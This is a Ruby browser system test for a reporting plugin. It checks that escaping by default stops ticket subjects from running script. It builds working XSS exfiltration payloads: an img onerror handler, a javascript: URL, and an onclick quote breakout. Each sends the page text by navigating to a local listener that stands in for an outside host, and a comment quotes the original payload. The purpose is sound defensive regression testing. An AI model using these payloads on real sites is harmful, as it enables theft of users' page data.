# frozen_string_literal: true

require 'socket'
require File.expand_path('../system_test_case', __dir__)

# ESCAPE BY DEFAULT (curator decision 2026-12-12), in a real browser.
#
# THE DEFECT, as the coordinator measured it at a96e0a8: a ticket subject holding
# `<img src=x onerror="location='http://…/?d='+…">`, printed by a report with a plain
# `{{ issue.subject }}`, ran its handler in the report frame of whoever opened the report, and
# the handler navigated the frame to an outside host with the page text in the query string. No
# sandbox token or CSP directive stops a frame navigating itself. So the test is a LISTENER on a
# local port standing in for the outside host, and the claim is about what reaches it.
#
# TWO EXAMPLES, AND THE SECOND IS WHAT MAKES THE FIRST MEAN ANYTHING. "No request arrived" is
# also what a broken listener, a wrong port or a page that never rendered would report. The
# control runs the same navigation from the TEMPLATE AUTHOR's own script and asserts the listener
# DOES receive it, with the report text. That is also the residual risk Jan accepted on
# 2026-12-12 (`docs/admin-guide.md`): an author can still do this; ticket data no longer can.
#
# RED on a96e0a8: run there, the first example received the request (see
# docs/security-2026-12/escape-by-default/README.md).
class ReporterDashboardsEscapeByDefaultSystemTest < ReporterDashboardsSystemTestCase
  # A one-thread HTTP listener that records request lines and answers 200.
  class Listener
    attr_reader :port

    def initialize
      @server = TCPServer.new('127.0.0.1', 0)
      @port = @server.addr[1]
      @requests = Queue.new
      @thread = Thread.new { serve }
    end

    def requests
      list = []
      list << @requests.pop until @requests.empty?
      @seen = (@seen || []) + list
    end

    def stop
      @thread.kill
      @server.close
    end

    private

    def serve
      loop do
        client = @server.accept
        line = client.gets.to_s
        @requests << line.strip
        client.write("HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nContent-Length: 2\r\n" \
                     "Connection: close\r\n\r\nok")
        client.close
      end
    rescue IOError, Errno::EBADF
      nil
    end
  end

  # How long "nothing arrived" is waited for. The handler fires as the image fails, which is
  # within milliseconds of the frame parsing; the control below arrives in well under a second.
  QUIET_SECONDS = 3

  def setup
    super
    @listener = Listener.new
  end

  def teardown
    @listener&.stop
    super
  end

  def exfil_to_listener
    "location='http://127.0.0.1:#{@listener.port}/?d='+encodeURIComponent(document.body.innerText)"
  end

  # Evidence for docs/security-2026-12/escape-by-default/, only when asked for: a screenshot of
  # the page and what the listener received.
  def evidence(name, received)
    dir = ENV['RRD_SHOTS_DIR']
    return if dir.blank?

    page.save_screenshot(File.join(dir, "#{name}.png"))
    File.write(File.join(dir, "#{name}-listener.txt"), received.map { |line| "#{line}\n" }.join)
  end

  def open_report(content)
    template = Template.create!(project: @project, author: @author, name: 'Escape check',
                                source: 'issues', output: 'combined', content: content,
                                visibility: Template::VISIBILITY_PUBLIC)
    visit project_reporter_template_path(@project, template)
    find('iframe.reporter-report-frame')
  end

  def test_a_ticket_subject_cannot_send_the_report_anywhere
    # `src="data:,"` and not the coordinator's `src=x`: on this test install the asset resolver
    # refuses `x` and fails the whole render (`asset_unresolved`, measured on a96e0a8), so the
    # handler would never reach a browser. A `data:` image passes the resolver and the frame's
    # `img-src data:`, fails to decode, and fires `onerror` — the measured navigation. (Since the
    # decision of 2026-12-12 an unresolvable image no longer fails the render: its address becomes
    # a transparent pixel, which decodes, so `src=x` would not fire `onerror` either.)
    payload = %(<img src="data:," onerror="#{exfil_to_listener}">)
    Issue.find(1).update_columns(subject: payload)

    frame = open_report('<h2>Open issues</h2><ul>{% for issue in issues %}' \
                        '<li class="s">{{ issue.subject }}</li>{% endfor %}</ul>')
    sleep QUIET_SECONDS
    received = @listener.requests
    evidence('report-page', received)

    assert_empty received, 'ticket data navigated the report frame to the listener'
    within_frame(frame) do
      assert_selector 'li.s', text: 'onerror=' # the payload is on the page, as text
      assert_no_selector 'img'
    end
  end

  # OUTPUT POLICY (S1, S2; curator decision 2026-12-12). Escaping does not change where a link
  # goes or what a handler runs, so these two need a CLICK.
  #
  # RED on 138969b, and HOW differs. The onclick example reached the listener. The javascript:
  # example did NOT: measured in Chromium 158, a clicked `javascript:` link inside a frame with
  # `sandbox="allow-scripts"` (no allow-same-origin) does not run at all, with or without the
  # frame's CSP; without the sandbox the same link does. So on screen in Chromium this was not
  # exploitable, and the example is red on 138969b through its second assertion (the href is
  # the address from the ticket, not `#`). The engine refuses it anyway: other browsers are not
  # measured here, and a PDF engine or a future sandbox change should not be what stands
  # between ticket data and a script.
  def test_a_javascript_url_from_ticket_data_does_not_run_when_clicked
    Issue.find(1).update_columns(subject: "javascript:#{exfil_to_listener}")

    frame = open_report('{% for issue in issues %}{% if issue.id == 1 %}' \
                        '<a id="go" href="{{ issue.subject }}">open</a>{% endif %}{% endfor %}')
    within_frame(frame) { find('#go').click }
    sleep QUIET_SECONDS
    received = @listener.requests
    evidence('javascript-url', received)

    assert_empty received, 'a javascript: URL from ticket data ran in the report frame'
    within_frame(frame) { assert_equal '#', evaluate_script("document.getElementById('go').getAttribute('href')") }
  end

  def test_a_quote_in_ticket_data_cannot_break_out_of_an_onclick_string
    Issue.find(1).update_columns(subject: "');#{exfil_to_listener};//")

    content = '{% for issue in issues %}{% if issue.id == 1 %}' \
              '<button id="go" onclick="console.log(\'{{ issue.subject }}\')">log</button>' \
              '{% endif %}{% endfor %}'
    frame = open_report(content)
    within_frame(frame) { find('#go').click }
    sleep QUIET_SECONDS
    received = @listener.requests
    evidence('onclick-string', received)

    assert_empty received, 'a quote in ticket data ended the onclick string and ran'
  end

  def test_control_an_authors_own_script_still_can_and_the_listener_sees_it
    frame = open_report("<p id=\"n\">{{ issues.size }} issues</p><script>#{exfil_to_listener}</script>")
    assert frame

    received = []
    eventually('the control navigation never reached the listener') do
      received += @listener.requests
      received.any?
    end

    evidence('author-script-control', received)
    assert_match(%r{\AGET /\?d=7%20issues}, received.first)
  end
end
